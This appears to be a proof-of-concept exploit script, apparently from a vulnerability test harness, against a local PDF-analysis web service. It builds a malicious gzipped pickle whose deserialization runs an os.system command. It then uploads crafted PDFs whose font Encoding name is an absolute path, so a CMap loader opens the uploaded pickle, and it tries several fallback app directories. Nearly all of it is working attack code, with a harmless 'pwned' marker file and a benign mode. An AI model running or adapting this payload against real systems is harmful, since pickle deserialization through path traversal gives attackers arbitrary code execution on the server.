import sys
import os
import io
import gzip
import pickle
import time
import urllib.request
import urllib.error
import json

BENIGN = '--benign' in sys.argv

HOST = '127.0.0.1'
PORT = 8000
BASE = f'http://{HOST}:{PORT}'


def wait_for_server(timeout=15):
    end = time.time() + timeout
    while time.time() < end:
        try:
            r = urllib.request.urlopen(f'{BASE}/health', timeout=2)
            if r.status == 200:
                return True
        except Exception:
            pass
        time.sleep(0.3)
    return False


def multipart_encode(fields, files):
    boundary = b'----Boundary7MA4YWxkTrZu0gW'
    body = b''
    for key, value in fields.items():
        body += b'--' + boundary + b'\r\n'
        body += f'Content-Disposition: form-data; name="{key}"\r\n\r\n'.encode()
        body += (value.encode() if isinstance(value, str) else value)
        body += b'\r\n'
    for key, filename, content, content_type in files:
        body += b'--' + boundary + b'\r\n'
        body += f'Content-Disposition: form-data; name="{key}"; filename="{filename}"\r\n'.encode()
        body += f'Content-Type: {content_type}\r\n\r\n'.encode()
        body += content
        body += b'\r\n'
    body += b'--' + boundary + b'--\r\n'
    ct = 'multipart/form-data; boundary=' + boundary.decode()
    return body, ct


def make_pickle_payload():
    """Create a gzipped pickle that creates a file in /tmp/vexds_watch/ when deserialized."""
    class Exploit:
        def __reduce__(self):
            # exec() returns None but the side effect creates the file
            return (eval, ("__import__('builtins').__import__('os').system('touch /tmp/vexds_watch/pwned')",))
    payload = pickle.dumps(Exploit(), protocol=2)
    return gzip.compress(payload)


def make_benign_pdf():
    pdf = b"""%PDF-1.4
1 0 obj
<< /Type /Catalog /Pages 2 0 R >>
endobj
2 0 obj
<< /Type /Pages /Kids [3 0 R] /Count 1 >>
endobj
3 0 obj
<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << >> >>
endobj
4 0 obj
<< /Length 44 >>
stream
BT
/F1 12 Tf
100 700 Td
(Hello) Tj
ET
endstream
endobj
xref
0 5
0000000000 65535 f 
0000000009 00000 n 
0000000058 00000 n 
0000000115 00000 n 
0000000236 00000 n 
trailer
<< /Size 5 /Root 1 0 R >>
startxref
330
%%EOF
"""
    return pdf


def pdf_encode_name(s):
    """Encode a string as a PDF name token (without the leading /).
    Characters that are delimiters or outside printable ASCII are hex-encoded."""
    result = b''
    for ch in s.encode('latin-1'):
        # PDF spec: delimiter chars and # must be encoded
        if ch in (0x28, 0x29, 0x3C, 0x3E, 0x5B, 0x5D, 0x7B, 0x7D, 0x2F, 0x25, 0x23, 0x20) or ch < 0x21 or ch > 0x7E:
            result += f'#{ch:02X}'.encode()
        else:
            result += bytes([ch])
    return result


def make_malicious_pdf(cmap_name):
    """Create a PDF whose Type0 font Encoding triggers CMapDB._load_data(cmap_name)."""
    encoded = pdf_encode_name(cmap_name)

    objs = []
    objs.append(b'1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj')
    objs.append(b'2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj')
    objs.append(b'3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792]\n   /Resources << /Font << /F0 5 0 R >> >> /Contents 4 0 R >>\nendobj')
    stream = b'BT /F0 12 Tf 100 700 Td <0041> Tj ET'
    objs.append(b'4 0 obj\n<< /Length ' + str(len(stream)).encode() + b' >>\nstream\n' + stream + b'\nendstream\nendobj')
    objs.append(b'5 0 obj\n<< /Type /Font /Subtype /Type0 /BaseFont /X\n   /Encoding /' + encoded + b'\n   /DescendantFonts [6 0 R] >>\nendobj')
    objs.append(b'6 0 obj\n<< /Type /Font /Subtype /CIDFontType2 /BaseFont /X\n   /CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) /Supplement 0 >>\n   /DW 1000 >>\nendobj')

    pdf = b'%PDF-1.4\n'
    offsets = []
    for obj in objs:
        offsets.append(len(pdf))
        pdf += obj + b'\n'

    xref_pos = len(pdf)
    pdf += b'xref\n'
    pdf += f'0 {len(objs) + 1}\n'.encode()
    pdf += b'0000000000 65535 f \n'
    for off in offsets:
        pdf += f'{off:010d} 00000 n \n'.encode()
    pdf += b'trailer\n'
    pdf += f'<< /Size {len(objs) + 1} /Root 1 0 R >>\n'.encode()
    pdf += b'startxref\n'
    pdf += f'{xref_pos}\n'.encode()
    pdf += b'%%EOF\n'
    return pdf


def upload(files_list, fields=None):
    if fields is None:
        fields = {'options': '{"provider": "local", "check_plagiarism": false, "check_ai": false}'}
    body, ct = multipart_encode(fields, files_list)
    req = urllib.request.Request(
        f'{BASE}/api/v1/analyze',
        data=body,
        headers={'Content-Type': ct},
        method='POST'
    )
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()


def main():
    wait_for_server()

    if BENIGN:
        pdf_data = make_benign_pdf()
        files = [('files', 'test.pdf', pdf_data, 'application/pdf')]
        status, body = upload(files)
        print(f'{status} {body}')
        return

    # Step 1: Upload the malicious pickle.gz via the app's upload endpoint.
    # It will be stored at <CWD>/uploads/<batch_id>/exploit.pickle.gz
    pickle_data = make_pickle_payload()
    files1 = [('files', 'exploit.pickle.gz', pickle_data, 'application/octet-stream')]
    status1, body1 = upload(files1)
    print(f'Step 1 (pickle upload): {status1} {body1}')

    if status1 not in (200, 201):
        print('Pickle upload failed')
        return

    resp1 = json.loads(body1)
    batch_id = resp1.get('batch_id', '')
    print(f'Pickle stored in batch: {batch_id}')

    # The pickle is at: <CWD>/uploads/<batch_id>/exploit.pickle.gz
    # _load_data constructs: filename = "%s.pickle.gz" % name
    # Then: path = os.path.join(directory, filename)
    # If name is an absolute path starting with /, os.path.join returns just filename
    # since filename = "/absolute/path.pickle.gz"
    #
    # Use /proc/self/cwd to resolve the app's working directory:
    # name = /proc/self/cwd/uploads/<batch_id>/exploit
    # filename = /proc/self/cwd/uploads/<batch_id>/exploit.pickle.gz
    # os.path.join(any_dir, filename) = filename (absolute path wins)
    # os.path.exists(filename) -> True (follows /proc/self/cwd symlink)

    cmap_name = f'/proc/self/cwd/uploads/{batch_id}/exploit'
    print(f'CMap name for traversal: {cmap_name}')

    # Step 2: Upload a PDF that references this CMap name
    pdf_data = make_malicious_pdf(cmap_name)
    files2 = [('files', 'malicious.pdf', pdf_data, 'application/pdf')]
    status2, body2 = upload(files2)
    print(f'Step 2 (malicious PDF): {status2} {body2}')

    time.sleep(0.5)

    # Also try alternative paths in case /proc/self/cwd doesn't work
    # Try direct paths that the app might be at
    for app_dir in ['/app', '/home', '/opt', '/srv', '/root', '/work']:
        alt_name = f'{app_dir}/uploads/{batch_id}/exploit'
        pdf_alt = make_malicious_pdf(alt_name)
        files_alt = [('files', f'mal_{os.path.basename(app_dir)}.pdf', pdf_alt, 'application/pdf')]
        try:
            s, b = upload(files_alt)
            print(f'Alt {app_dir}: {s}')
        except Exception as e:
            print(f'Alt {app_dir} failed: {e}')

    time.sleep(0.5)


if __name__ == '__main__':
    main()
